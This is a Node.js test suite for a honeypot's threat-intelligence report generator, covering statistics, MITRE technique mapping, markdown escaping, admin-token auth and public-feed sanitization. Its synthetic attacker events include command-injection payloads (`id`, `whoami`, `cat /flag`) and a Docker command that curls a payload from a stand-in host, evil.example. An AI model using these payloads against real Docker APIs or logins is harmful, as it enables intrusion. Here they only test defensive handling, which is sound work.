import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';

import { buildCtiReportData, renderCtiMarkdown } from '../lib/cti/report.mjs';
import { MemoryStore, setStoreForTests } from '../lib/honeypot/store.mjs';
import { handleHoneypot, buildPublicFeed, buildAdminLogs } from '../lib/honeypot/handler.mjs';
import { startServer } from '../scripts/dev-server.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const CLI = path.join(ROOT, 'scripts/cti-report.mjs');
const execFileP = promisify(execFile);
const NOW = Date.UTC(2026, 11, 26, 12, 0, 0);
const HOUR = 3_600_000;

function rawHttp({ port, path: p, method = 'GET', headers = {}, body = '' }) {
  return new Promise((resolve, reject) => {
    const req = http.request({
      host: '127.0.0.1', port, path: p, method,
      headers: { 'Content-Length': Buffer.byteLength(body), ...headers },
    }, res => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, text: Buffer.concat(chunks).toString('utf8') }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

function baseEv(over = {}) {
  return {
    ts: NOW - 1 * HOUR, ipHash: 'b'.repeat(64), ipMasked: '198.51.100.x', country: 'ES',
    method: 'GET', path: '/.env', trapId: 'env', uaShort: 'curl', family: 'curl',
    score: 35, isArtex: false, isCanary: false, isSecretHit: false, isBait: false,
    isBaseline: false, isMaze: false, isTarpit: false, tarpitMs: 0, outcome: 'SEÑUELO',
    reasons: [], ...over,
  };
}

function syntheticEvents() {
  const A = 'a'.repeat(64);
  const evs = [
    // Actor A: identity rotation across 4 User-Agents + high score + docker poc
    baseEv({ ts: NOW - 20 * HOUR, ipHash: A, ipMasked: '185.210.18.x', country: 'ES', uaShort: 'artex-recon', family: 'ARTEX recon', trapId: 'env', path: '/.env', score: 85, isArtex: true, isSecretHit: true }),
    baseEv({ ts: NOW - 19 * HOUR, ipHash: A, ipMasked: '185.210.18.x', country: 'ES', uaShort: 'curl', family: 'curl', trapId: 'docker', path: '/v1.44/containers/create?name=artex-poc-9', method: 'POST', score: 90, isArtex: true, isSecretHit: true, reasons: ['artex_container_name', 'docker_ua_python_headers'], detail: '{"Cmd":["sh","-c","echo `id`"],"Env":"A=B"}' }),
    baseEv({ ts: NOW - 18 * HOUR, ipHash: A, ipMasked: '185.210.18.x', country: 'ES', uaShort: 'Docker-Client + zstd', family: 'docker-client', trapId: 'docker', path: '/v1.44/containers/cid123/exec', method: 'POST', score: 95, isArtex: true, isTarpit: true, tarpitMs: 120_000, reasons: ['docker_ua_python_headers'], detail: 'cmd=`cat /flag`\nsecond line | pipe' }),
    baseEv({ ts: NOW - 17 * HOUR, ipHash: A, ipMasked: '185.210.18.x', country: 'ES', uaShort: 'python-requests', family: 'python-requests', trapId: 'baseline', path: '/zz_artx_bogus_443/', score: 40, isBaseline: true }),
    // Actor B: honeytoken canary reuse with backtick/newline detail
    baseEv({ ts: NOW - 5 * HOUR, ipHash: 'c'.repeat(64), ipMasked: '203.0.113.x', country: 'US', method: 'POST', path: '/admin/login', trapId: 'canary', uaShort: 'python-requests', score: 100, isCanary: true, isArtex: true, outcome: 'HONEYTOKEN', reasons: ['credential_reuse_login'], detail: 'user=admin&pass=`whoami`\nrotated' }),
    // Actor C: mild single probe (below actor thresholds: probes=1, score=20, no canary)
    baseEv({ ts: NOW - 2 * HOUR, ipHash: 'd'.repeat(64), ipMasked: '192.0.2.x', country: 'DE', path: '/foo', trapId: 'other', score: 20, outcome: 'REGISTRADO' }),
    // Old event outside the 168h window: MUST be excluded everywhere
    baseEv({ ts: NOW - 200 * HOUR, ipHash: 'e'.repeat(64), ipMasked: '45.45.45.x', country: 'RU', path: '/.git/config', trapId: 'git', uaShort: 'old-scanner', score: 100, isArtex: true }),
  ];
  return evs;
}

test('CTI data builder computes window-filtered stats, actors, MITRE and safe IOCs', () => {
  const data = buildCtiReportData({ events: syntheticEvents(), nowMs: NOW, windowHours: 168, lang: 'es' });

  assert.equal(data.meta.tlp, 'TLP:CLEAR');
  assert.equal(data.meta.lang, 'es');
  assert.equal(data.meta.title, 'Informe CTI — Honeypot pizca.me');
  assert.equal(data.meta.from, new Date(NOW - 168 * HOUR).toISOString());
  assert.equal(data.meta.to, new Date(NOW).toISOString());
  assert.equal(data.meta.windowHours, 168);

  // 6 in-window events, old RU event excluded
  assert.equal(data.summary.probes, 6);
  assert.equal(data.summary.uniqueSources, 3);
  assert.equal(data.summary.artexProbes, 4);
  assert.equal(data.summary.artexPct, 66.7);
  assert.equal(data.summary.canaryHits, 1);
  assert.equal(data.summary.uniqueCountries, 3);
  assert.equal(data.summary.countriesList[0], 'ES');
  assert.ok(data.summary.countriesList.includes('DE') && data.summary.countriesList.includes('US'));
  assert.ok(!data.summary.countriesList.includes('RU'), 'out-of-window country excluded');
  assert.equal(data.summary.tarpitMinutes, 2.0);
  assert.equal(data.summary.secretHits, 2);
  assert.equal(data.summary.mazeEvents, 0);

  assert.ok(data.insights.length >= 3 && data.insights.length <= 5);
  assert.ok(data.insights.some(s => s.includes('6') && s.includes('3')));

  // Actor A profile
  const actorA = data.actors.find(a => a.sourceId === 'a'.repeat(12));
  assert.ok(actorA, 'actor A included');
  assert.equal(actorA.probes, 4);
  assert.equal(actorA.uaCount, 4);
  assert.equal(actorA.rotatedIdentity, true);
  assert.equal(actorA.maxScore, 95);
  assert.deepEqual(actorA.uas, [...actorA.uas].sort());
  for (const f of ['identity_rotation', 'docker_poc', 'artex_ua', 'tarpit_trapped']) {
    assert.ok(actorA.flags.includes(f), `expected flag ${f}`);
  }
  assert.ok(!actorA.flags.includes('canary_reuse'));
  assert.ok(data.actors.some(a => a.sourceId === 'c'.repeat(12) && a.flags.includes('canary_reuse')), 'canary actor included despite 1 probe');
  assert.ok(!data.actors.some(a => a.sourceId === 'd'.repeat(12)), 'low-signal single probe not an actor');
  assert.ok(!data.actors.some(a => a.sourceId === 'e'.repeat(12)), 'out-of-window actor excluded');

  assert.equal(data.canaryIncidents.length, 1);
  assert.equal(data.canaryIncidents[0].callbackIpMasked, '203.0.113.x');
  assert.equal(data.dockerActivity.length, 2);
  assert.equal(data.dockerActivity[0].path, '/v1.44/containers/cid123/exec', 'docker activity newest first');

  const mitreIds = data.mitre.map(m => m.id);
  for (const id of ['T1552.001', 'T1610', 'T1059', 'T1595.002', 'T1078']) {
    assert.ok(mitreIds.includes(id), `expected MITRE ${id}`);
  }
  for (const absent of ['T1110', 'T1213', 'T1083']) {
    assert.ok(!mitreIds.includes(absent), `unobserved technique ${absent} must not appear`);
  }
  for (const m of data.mitre) assert.ok(m.evidenceCount > 0);

  assert.equal(data.timeline.reduce((acc, d) => acc + d.probes, 0), 6);
  const dates = data.timeline.map(d => d.date);
  assert.deepEqual(dates, [...dates].sort(), 'timeline sorted oldest first');
  assert.ok(dates.every(d => d >= data.meta.from.slice(0, 10) && d <= data.meta.to.slice(0, 10)));

  assert.ok(data.iocs.maskedIpRangesDefanged.includes('185[.]210[.]18[.]0/24'));
  assert.match(data.iocs.actionableWarning, /\/24/);
  assert.match(data.iocs.actionableWarning, /HONEYPOT_SECRET/);
  assert.ok(data.iocs.userAgentTags.includes('artex-recon'));
});

test('Markdown renderer outputs analyst sections, escapes detail backticks/newlines and warns against blocking', () => {
  const data = buildCtiReportData({ events: syntheticEvents(), nowMs: NOW, windowHours: 168, lang: 'es' });
  const md = renderCtiMarkdown(data);

  assert.ok(md.startsWith('# Informe CTI — Honeypot pizca.me\n'));
  for (const section of [
    'TLP:CLEAR', '## Resumen ejecutivo', '## Metodología y confianza', '## Distribución por señuelo',
    '## Firmas de cliente', '## Actores y campañas sospechosas', '## Incidentes de honeytoken',
    '## Actividad en API Docker simulada', '## Tácticas y técnicas MITRE ATT&CK', '## Línea temporal diaria',
    '## Indicadores (IOCs) para correlación',
  ]) assert.ok(md.includes(section), `missing section ${section}`);

  assert.ok(md.includes('> **AVISO') || md.includes('> **WARNING'), 'prominent blockquote warning');
  assert.ok(md.includes('artex-detector'), 'methodology mentions artex-detector exclusion');
  assert.ok(md.includes('█'), 'timeline ASCII bar rendered');

  // Backticks inside detail replaced with single quotes so inline code never breaks
  assert.ok(!md.includes('`cat /flag`'), 'raw inner backtick span not leaked');
  assert.ok(md.includes("'cat /flag'"), 'backtick converted to apostrophe');
  assert.ok(md.includes("'whoami'"), 'canary detail backticks escaped too');
  assert.ok(!md.includes('second line | pipe'), 'newline + pipe detail was flattened/escaped');

  // Every markdown table row has balanced unescaped pipes (rows never split by detail)
  for (const line of md.split('\n')) {
    if (!line.startsWith('| ')) continue;
    const pipes = (line.match(/(?<!\\)\|/g) || []).length;
    assert.ok(pipes >= 3 && pipes <= 10, `suspicious pipe count in row: ${line}`);
  }

  const enMd = renderCtiMarkdown(buildCtiReportData({ events: syntheticEvents(), nowMs: NOW, windowHours: 168, lang: 'en' }));
  assert.ok(enMd.startsWith('# CTI Report — pizca.me Honeypot'));
  assert.ok(enMd.includes('## Executive summary'));
});

test('Empty window produces honest zero-event report with no phantom MITRE techniques', () => {
  const data = buildCtiReportData({ events: syntheticEvents(), nowMs: NOW, windowHours: 1, lang: 'es' });
  // windowHours=1 still has the NOW-2h / NOW-5h outside, check truly empty window via filter
  const empty = buildCtiReportData({ events: [], nowMs: NOW, windowHours: 1 });
  assert.equal(empty.summary.probes, 0);
  assert.deepEqual(empty.mitre, []);
  assert.ok(empty.insights.some(s => /No se registraron capturas/i.test(s)));
  const md = renderCtiMarkdown(empty);
  assert.ok(md.includes('Sin reúso de honeytokens en la ventana'));
  assert.ok(md.includes('Sin actividad en Docker en la ventana'));
  assert.ok(data.summary.probes < 6, 'narrow window filtered older in-set events');
});

test('non-login POST detail sanitized in private logs; login passwords NEVER stored raw; nothing in public feed', async () => {
  const store = new MemoryStore();
  const prevToken = process.env.HONEYPOT_ADMIN_TOKEN;
  process.env.HONEYPOT_ADMIN_TOKEN = 'cti-privacy-token';
  try {
    const marker = 'TOP_SECRET_MARKER_424242';
    const loginPass = 'VictimSecretLoginPass_987654';
    await handleHoneypot({
      method: 'POST', pathname: '/v1.44/containers/create',
      bodyText: `{"Cmd":["${marker}"]}\nwith\ttabs\x00and\r\nnewlines ${'x'.repeat(300)}`,
      ip: '198.51.100.77', country: 'NL', store, noDelay: true, nowMs: Date.now(),
      headers: { 'user-agent': 'curl/8.0', 'content-type': 'application/json' },
    });
    await handleHoneypot({
      method: 'POST', pathname: '/admin/login',
      bodyText: `username=admin&password=${loginPass}\nwith\ttabs\x00and\r\nnewlines`,
      ip: '198.51.100.78', country: 'NL', store, noDelay: true, nowMs: Date.now(),
      headers: { 'user-agent': 'curl/8.0', 'content-type': 'application/x-www-form-urlencoded' },
    });

    const agg = await store.getAggregates();
    const dockerEv = agg.events.find(e => e.trapId === 'docker');
    const loginEv = agg.events.find(e => e.trapId === 'login');
    assert.ok(dockerEv && dockerEv.detail.includes(marker), 'non-login detail stored on internal event');
    assert.ok(dockerEv.detail.length <= 140, 'detail capped to 140 chars');
    assert.ok(!/[\r\n\x00\t]/.test(dockerEv.detail), 'control chars/newlines stripped from detail');
    assert.ok(loginEv && loginEv.detail.includes('login_attempts=1'), 'login detail is credential fingerprint summary');
    assert.ok(!JSON.stringify(agg.events).includes(loginPass), 'login password never stored raw in events');

    const admin = await buildAdminLogs(store, { tokenHeader: 'cti-privacy-token' });
    assert.equal(admin.status, 200);
    assert.ok(admin.body.includes(marker), 'admin NDJSON includes non-login detail');
    assert.ok(!admin.body.includes(loginPass), 'admin NDJSON never exposes raw login password');
    for (const line of admin.body.trim().split('\n')) JSON.parse(line);
    assert.ok(admin.body.includes('"detail":'));

    const feed = await buildPublicFeed(store, { forceFresh: true });
    assert.ok(!JSON.stringify(feed).includes(marker) && !JSON.stringify(feed).includes(loginPass), 'detail marker never leaks to public feed');
    for (const cap of feed.captures) assert.ok(!('detail' in cap), 'public capture has no detail key');
  } finally {
    if (prevToken === undefined) delete process.env.HONEYPOT_ADMIN_TOKEN;
    else process.env.HONEYPOT_ADMIN_TOKEN = prevToken;
  }
});

test('Store retains up to 2000 events while /api/hp-logs default stays 200 and limit=2000 works', async () => {
  const store = new MemoryStore();
  for (let i = 0; i < 250; i++) {
    await store.recordEvent(baseEv({ ts: NOW - i * 1000, ipHash: String(i % 10).repeat(64) }));
  }
  const agg = await store.getAggregates();
  assert.equal(agg.events.length, 250, 'store returns more than legacy 200 events');

  const prevToken = process.env.HONEYPOT_ADMIN_TOKEN;
  process.env.HONEYPOT_ADMIN_TOKEN = 'cti-limit-token';
  try {
    const def = await buildAdminLogs(store, { tokenHeader: 'cti-limit-token' });
    assert.equal(def.body.trim().split('\n').length, 200, 'default admin logs stays 200');
    const all = await buildAdminLogs(store, { tokenHeader: 'cti-limit-token', limit: 2000 });
    assert.equal(all.body.trim().split('\n').length, 250, 'limit=2000 pulls all 250');
  } finally {
    if (prevToken === undefined) delete process.env.HONEYPOT_ADMIN_TOKEN;
    else process.env.HONEYPOT_ADMIN_TOKEN = prevToken;
  }
});

test('HTTP /api/cti-report auth, methods, formats, params, download and 503 handling', async t => {
  const prevToken = process.env.HONEYPOT_ADMIN_TOKEN;
  const TOKEN = 'cti-http-admin-token-123';
  process.env.HONEYPOT_ADMIN_TOKEN = TOKEN;
  process.env.HONEYPOT_MAX_TARPIT_MS = '0';
  const store = new MemoryStore();
  setStoreForTests(store);

  await handleHoneypot({
    method: 'GET', pathname: '/.env', ip: '203.0.113.40', country: 'ES', store, noDelay: true,
    headers: { 'user-agent': 'artex-recon/1.0' },
  });
  await handleHoneypot({
    method: 'POST', pathname: '/v1.44/containers/create?name=artex-poc-1', ip: '203.0.113.41', country: 'ES', store, noDelay: true,
    bodyText: '{"Cmd":["id"]}', headers: { 'user-agent': 'Docker-Client/27.1.1', 'accept-encoding': 'zstd' },
  });

  const server = await startServer({ port: 0 });
  const port = server.address().port;
  t.after(() => {
    server.close();
    setStoreForTests(null);
    if (prevToken === undefined) delete process.env.HONEYPOT_ADMIN_TOKEN;
    else process.env.HONEYPOT_ADMIN_TOKEN = prevToken;
  });

  const H = { Authorization: `Bearer ${TOKEN}` };

  assert.equal((await rawHttp({ port, path: '/api/cti-report' })).status, 401);
  assert.equal((await rawHttp({ port, path: '/api/cti-report', headers: { Authorization: 'Bearer wrong' } })).status, 401);

  const post = await rawHttp({ port, path: '/api/cti-report', method: 'POST', headers: H, body: 'x=1' });
  assert.equal(post.status, 405);
  assert.equal(post.headers.allow, 'GET, HEAD');
  assert.equal(post.headers['cache-control'], 'no-store');

  const jr = await rawHttp({ port, path: '/api/cti-report?format=json&hours=24', headers: H });
  assert.equal(jr.status, 200);
  assert.ok(jr.headers['content-type'].includes('application/json'));
  assert.equal(jr.headers['cache-control'], 'no-store');
  const jd = JSON.parse(jr.text);
  for (const k of ['meta', 'summary', 'insights', 'traps', 'userAgents', 'actors', 'canaryIncidents', 'dockerActivity', 'mitre', 'timeline', 'iocs']) {
    assert.ok(k in jd, `JSON report has ${k}`);
  }
  assert.equal(jd.meta.windowHours, 24);
  assert.ok(jd.summary.probes >= 2);

  // Header token auth + days param + clamping
  const viaHeader = await rawHttp({ port, path: '/api/cti-report?format=json&days=2', headers: { 'x-honeypot-token': TOKEN } });
  assert.equal(JSON.parse(viaHeader.text).meta.windowHours, 48);
  const clamped = JSON.parse((await rawHttp({ port, path: '/api/cti-report?format=json&hours=99999', headers: H })).text);
  assert.equal(clamped.meta.windowHours, 720);

  const md = await rawHttp({ port, path: '/api/cti-report', headers: H });
  assert.equal(md.status, 200);
  assert.ok(md.headers['content-type'].includes('text/markdown'));
  assert.ok(md.text.includes('# Informe CTI'));
  assert.ok(md.text.includes('TLP:CLEAR'));

  const en = await rawHttp({ port, path: '/api/cti-report?lang=en&format=md', headers: H });
  assert.ok(en.text.includes('# CTI Report'));

  const dl = await rawHttp({ port, path: '/api/cti-report?download=1', headers: H });
  assert.match(dl.headers['content-disposition'] || '', /^attachment; filename="cti-\d{4}-\d{2}-\d{2}\.md"$/);
  const dlJson = await rawHttp({ port, path: '/api/cti-report?download=1&format=json', headers: H });
  assert.match(dlJson.headers['content-disposition'] || '', /^attachment; filename="cti-\d{4}-\d{2}-\d{2}\.json"$/);

  const head = await rawHttp({ port, path: '/api/cti-report', method: 'HEAD', headers: H });
  assert.equal(head.status, 200);

  // Unset token -> 503, then restore
  delete process.env.HONEYPOT_ADMIN_TOKEN;
  try {
    const r503 = await rawHttp({ port, path: '/api/cti-report', headers: H });
    assert.equal(r503.status, 503);
    assert.deepEqual(JSON.parse(r503.text), { error: 'admin_token_not_configured' });
    assert.equal(r503.headers['cache-control'], 'no-store');
  } finally {
    process.env.HONEYPOT_ADMIN_TOKEN = TOKEN;
  }
});

test('CLI smoke test writes dated and latest .md/.json from live local server', async t => {
  const prevToken = process.env.HONEYPOT_ADMIN_TOKEN;
  const TOKEN = 'cti-cli-admin-token-456';
  process.env.HONEYPOT_ADMIN_TOKEN = TOKEN;
  const store = new MemoryStore();
  setStoreForTests(store);

  await handleHoneypot({
    method: 'GET', pathname: '/.env', ip: '203.0.113.60', country: 'ES', store, noDelay: true,
    headers: { 'user-agent': 'artex-recon/1.0' },
  });

  const server = await startServer({ port: 0 });
  const port = server.address().port;
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'cti-cli-test-'));
  t.after(() => {
    server.close();
    setStoreForTests(null);
    fs.rmSync(tmpDir, { recursive: true, force: true });
    if (prevToken === undefined) delete process.env.HONEYPOT_ADMIN_TOKEN;
    else process.env.HONEYPOT_ADMIN_TOKEN = prevToken;
  });

  const url = `http://127.0.0.1:${port}`;
  const { stdout } = await execFileP(process.execPath, [
    CLI, '--url', url, '--token', TOKEN, '--hours', '24', '--out', tmpDir, '--latest',
  ], { encoding: 'utf8', env: { ...process.env, HONEYPOT_ADMIN_TOKEN: '' } });
  assert.ok(stdout.includes('Informe CTI generado'));

  const files = fs.readdirSync(tmpDir).sort();
  const datedMd = files.filter(f => /^cti-\d{4}-\d{2}-\d{2}_\d{4}\.md$/.test(f));
  const datedJson = files.filter(f => /^cti-\d{4}-\d{2}-\d{2}_\d{4}\.json$/.test(f));
  assert.equal(datedMd.length, 1, `dated md written: ${files.join(', ')}`);
  assert.equal(datedJson.length, 1, `dated json written: ${files.join(', ')}`);
  assert.ok(files.includes('latest.md') && files.includes('latest.json'));

  const mdTxt = fs.readFileSync(path.join(tmpDir, 'latest.md'), 'utf8');
  assert.ok(mdTxt.startsWith('# Informe CTI — Honeypot pizca.me'));
  assert.equal(mdTxt, fs.readFileSync(path.join(tmpDir, datedMd[0]), 'utf8'), 'latest.md matches dated md');
  const parsed = JSON.parse(fs.readFileSync(path.join(tmpDir, 'latest.json'), 'utf8'));
  assert.equal(parsed.meta.lang, 'es');
  assert.ok(parsed.summary.probes >= 1);

  // CLI exits non-zero with clear message on bad token (async exec so in-process server stays responsive)
  let badErr = null;
  try {
    await execFileP(process.execPath, [CLI, '--url', url, '--token', 'bad-token', '--out', tmpDir], { encoding: 'utf8' });
  } catch (err) { badErr = err; }
  assert.ok(badErr && badErr.code !== 0, 'bad token exits non-zero');
  assert.ok(String(badErr.stderr || '').includes('401'), `stderr mentions 401: ${badErr.stderr}`);
});

test('Markdown tables render pipe-delimited rows with matching column counts', () => {
  const ev = (over) => ({
    ts: NOW - HOUR, ipHash: 'a'.repeat(64), ipMasked: '203.0.113.x', country: 'ES', asn: '', method: 'GET',
    path: '/.env', trapId: 'env', uaShort: 'artex-recon', family: 'ARTEX recon', score: 75, isArtex: true,
    isCanary: false, isSecretHit: true, isBait: true, isBaseline: false, isMaze: false, isTarpit: false,
    outcome: 'SEÑUELO', dwell: '—', tarpitMs: 0, reasons: [], ...over,
  });
  for (const lang of ['es', 'en']) {
    const data = buildCtiReportData({ events: [ev(), ev({ ts: NOW - 2 * HOUR, isCanary: true, outcome: 'HONEYTOKEN', method: 'POST' })], nowMs: NOW, windowHours: 24, lang });
    const md = renderCtiMarkdown(data);
    const lines = md.split('\n');
    let checkedTables = 0;
    for (let i = 0; i < lines.length; i++) {
      if (/^\|\s*-{3}/.test(lines[i])) {
        const expectedPipes = lines[i].split(' | ').length;
        let j = i + 1, rows = 0;
        while (j < lines.length && lines[j].startsWith('|')) {
          assert.ok(lines[j].endsWith(' |'), `table row ends with pipe: ${lines[j]}`);
          assert.equal(lines[j].split(' | ').length, expectedPipes, `row column count matches header: ${lines[j]}`);
          rows++; j++;
        }
        const hasEmptyNote = lines.slice(i + 1, i + 4).some(l => /^_.+_$/.test(l || ''));
        assert.ok(rows >= 1 || hasEmptyNote, 'table has either body rows or an italic empty-state note');
        checkedTables++;
      }
    }
    assert.ok(checkedTables >= 5, `expected multiple populated tables, got ${checkedTables}`);
  }
});

test('Public CTI report endpoint and /reports.html page expose sanitized data only and respect CSP', async (t) => {
  const prevToken = process.env.HONEYPOT_ADMIN_TOKEN;
  const TOKEN = 'pub-report-secret-token-999';
  process.env.HONEYPOT_ADMIN_TOKEN = TOKEN;
  process.env.HONEYPOT_MAX_TARPIT_MS = '0';
  const store = new MemoryStore();
  setStoreForTests(store);
  const { resetPublicReportCache } = await import('../api/public-report.js');
  resetPublicReportCache();

  await handleHoneypot({
    method: 'POST', pathname: '/v1.44/containers/create?name=zz_artex_check', ip: '198.51.100.77', country: 'NL', store, noDelay: true,
    bodyText: '{"Cmd":["curl","http://evil.example/payload"]}', headers: { 'user-agent': 'Docker-Client/27.1.1', 'accept-encoding': 'zstd' },
  });
  await handleHoneypot({
    method: 'POST', pathname: '/login', ip: '198.51.100.77', country: 'NL', store, noDelay: true,
    bodyText: 'user=admin&pass=SuperSecretAttempt123', headers: { 'user-agent': 'python-requests/2.31' },
  });

  const server = await startServer({ port: 0 });
  const port = server.address().port;
  t.after(() => {
    server.close();
    setStoreForTests(null);
    resetPublicReportCache();
    if (prevToken === undefined) delete process.env.HONEYPOT_ADMIN_TOKEN;
    else process.env.HONEYPOT_ADMIN_TOKEN = prevToken;
  });

  // Public JSON without any token
  const pub = await rawHttp({ port, path: '/api/public-report?format=json&days=7' });
  assert.equal(pub.status, 200);
  assert.ok(pub.headers['content-type'].includes('application/json'));
  assert.ok((pub.headers['cache-control'] || '').includes('max-age'));
  assert.ok(!pub.text.includes('SuperSecretAttempt123'), 'command/password detail hidden publicly');
  assert.ok(!pub.text.includes('curl'), 'docker command detail hidden publicly');
  assert.ok(!pub.text.includes('198.51.100.77'), 'full IP never leaked');
  assert.ok(pub.text.includes('198.51.100.x'), 'masked IP still present');

  const pj = JSON.parse(pub.text);
  assert.equal(pj.meta.access, 'public');
  for (const a of pj.actors) {
    assert.match(a.sourceId, /^actor-\d+$/);
    assert.ok(!('detail' in a));
    assert.equal(new Date(a.lastSeen).getUTCMinutes(), 0, 'public timestamps rounded to hour');
  }
  for (const row of [...pj.dockerActivity, ...pj.canaryIncidents]) {
    assert.ok(!('detail' in row), 'detail key absent in public report rows');
  }
  // Full endpoint with token DOES include source hashes and detail
  const full = JSON.parse((await rawHttp({ port, path: '/api/cti-report?format=json&days=7', headers: { Authorization: `Bearer ${TOKEN}` } })).text);
  assert.equal(full.meta.access, 'full');
  assert.ok(full.dockerActivity.some(d => d.detail && d.detail.includes('curl')), 'full report has command detail');

  // Public markdown also clean and pipe-formatted
  const pubMd = await rawHttp({ port, path: '/api/public-report?format=md' });
  assert.equal(pubMd.status, 200);
  assert.ok(pubMd.headers['content-type'].includes('text/markdown'));
  assert.ok(!pubMd.text.includes('curl'));
  assert.ok(pubMd.text.includes('actor-1'));
  assert.ok(pubMd.text.includes('`actor-1`'));

  // Method guard
  assert.equal((await rawHttp({ port, path: '/api/public-report', method: 'POST' })).status, 405);

  // Page served directly (not honeypot decoy) with strict CSP and zero inline scripts
  const page = await rawHttp({ port, path: '/reports.html' });
  assert.equal(page.status, 200);
  assert.ok(page.text.includes('id="reportRoot"'));
  assert.ok(page.text.includes('/assets/js/reports.js'));
  for (const m of page.text.matchAll(/<script\b[^>]*>/gi)) assert.ok(/src=/.test(m[0]), 'no inline script blocks on reports.html');
  assert.ok((page.headers['content-security-policy'] || '').includes("script-src 'self'"));
  assert.ok(!fs.readFileSync(path.join(ROOT, 'reports.html'), 'utf8').includes('<style>'));
});
